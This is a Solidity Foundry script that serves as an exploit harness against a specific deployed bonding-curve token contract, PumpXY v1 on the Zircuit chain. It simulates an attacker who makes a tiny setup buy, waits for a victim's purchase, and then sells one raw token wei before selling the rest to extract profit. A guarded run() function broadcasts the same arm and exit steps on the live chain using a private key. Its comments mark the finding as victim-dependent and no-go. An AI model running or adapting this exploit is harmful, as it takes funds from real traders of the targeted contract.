// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.24;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface ICoin {
    function buy(uint256 minOut) external payable;
    function sell(uint256 quantity, uint256 minReturn) external;
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function cap() external view returns (uint96);
}

/// @notice PumpXY v1 bonding-curve wedge harness (Zircuit chain id 48900).
///         This finding is NO-GO because it is victim-dependent: no third-party
///         buy exists at the pinned block. The default `simulate()` entrypoint
///         is a fork simulation (no broadcast, no key). The guarded `run()`
///         entrypoint only builds broadcast txs when CONFIRM_BROADCAST=YES and
///         reads PRIVATE_KEY from the environment (never from a file).
contract PumpXYWedge is Script {
    uint256 internal constant PIN_BLOCK = 39102854;
    address internal constant COIN = 0xdFe9Ce0Ce67ABE5e3bA158591345F49AbCCE53b2;
    uint256 internal constant SETUP_WEI = 1_000_000_000_000; // 1e12 wei = 0.000001 ETH
    uint256 internal constant MODEL_VICTIM_WEI = 0.1 ether;

    function _logState(string memory tag, address actor) internal view {
        console.log(tag);
        console.log("coin_balance_wei", address(COIN).balance);
        console.log("totalSupply", ICoin(COIN).totalSupply());
        console.log("cap", uint256(ICoin(COIN).cap()));
        console.log("actor_coin_balance", ICoin(COIN).balanceOf(actor));
    }

    /// @notice Default dry-run: fork simulation of the conditional trap with a
    ///         cheatcode-funded attacker and a simulated third-party victim buy.
    ///         Never broadcasts; does not read PRIVATE_KEY.
    function simulate() external {
        address attacker = address(0xA11CE);
        address victim = address(0xBEEF);
        vm.deal(attacker, 10 ether);
        vm.deal(victim, 1 ether);
        _logState("before", attacker);
        uint256 start = attacker.balance;

        vm.startPrank(attacker);
        ICoin(COIN).buy{value: SETUP_WEI}(0);
        vm.stopPrank();
        uint256 paid = start - attacker.balance;
        console.log("setup_paid_wei", paid);
        console.log("attacker_tokens_after_setup", ICoin(COIN).balanceOf(attacker));

        vm.prank(victim);
        ICoin(COIN).buy{value: MODEL_VICTIM_WEI}(0);
        console.log("victim_paid_wei", MODEL_VICTIM_WEI);
        console.log("victim_tokens", ICoin(COIN).balanceOf(victim));
        console.log("coin_balance_after_victim", address(COIN).balance);

        vm.startPrank(attacker);
        uint256 b1 = attacker.balance;
        ICoin(COIN).sell(1, 0);
        console.log("attacker_got_1wei_token", attacker.balance - b1);
        uint256 b2 = attacker.balance;
        ICoin(COIN).sell(ICoin(COIN).balanceOf(attacker), 0);
        console.log("attacker_got_rest", attacker.balance - b2);
        vm.stopPrank();

        uint256 netDelta = attacker.balance - start; // already net of the setup buy paid
        uint256 grossReceipts = netDelta + paid;
        console.log("attacker_gross_receipts_wei", grossReceipts);
        console.log("attacker_net_profit_conditional_wei", netDelta);
        console.log("victim_realizable_if_sells_all_wei", _calcSaleReturn(address(COIN), ICoin(COIN).balanceOf(victim)));
    }

    function _calcSaleReturn(address coin, uint256 q) internal view returns (uint256 v) {
        (bool ok, bytes memory ret) = coin.staticcall(abi.encodeWithSelector(0x69fcd4ac, q));
        require(ok, "calcSaleReturn failed");
        v = abi.decode(ret, (uint256));
    }

    /// @notice Guarded real broadcast path. Requires explicit env confirmation.
    ///         ACTION=arm  -> send minimal setup buy on 0xdFe9...
    ///         ACTION=exit -> sell 1 raw token wei, then sell remaining balance
    ///                        (only profitable if a victim buy created a wedge).
    function run() external {
        require(
            keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("NO")))) ==
                keccak256(bytes("YES")),
            "Refusing: set CONFIRM_BROADCAST=YES and run with --broadcast"
        );
        string memory action = vm.envOr("ACTION", string("arm"));
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address actor = vm.addr(pk);

        // Preflight reads at the live fork state.
        require(address(COIN).code.length == 8381, "coin bytecode size changed");
        require(ICoin(COIN).cap() == 9 ether, "cap changed");
        console.log("actor_eth_balance_wei", actor.balance);
        console.log("coin_balance_before_wei", address(COIN).balance);
        console.log("coin_supply_before", ICoin(COIN).totalSupply());

        vm.startBroadcast(pk);
        if (keccak256(bytes(action)) == keccak256(bytes("arm"))) {
            require(actor.balance >= SETUP_WEI, "actor lacks setup wei");
            ICoin(COIN).buy{value: SETUP_WEI}(0);
        } else if (keccak256(bytes(action)) == keccak256(bytes("exit"))) {
            uint256 bal = ICoin(COIN).balanceOf(actor);
            require(bal > 0, "no token position to exit");
            ICoin(COIN).sell(1, 0);
            uint256 rest = ICoin(COIN).balanceOf(actor);
            if (rest > 0) ICoin(COIN).sell(rest, 0);
        } else {
            revert("ACTION must be arm or exit");
        }
        vm.stopBroadcast();
    }
}
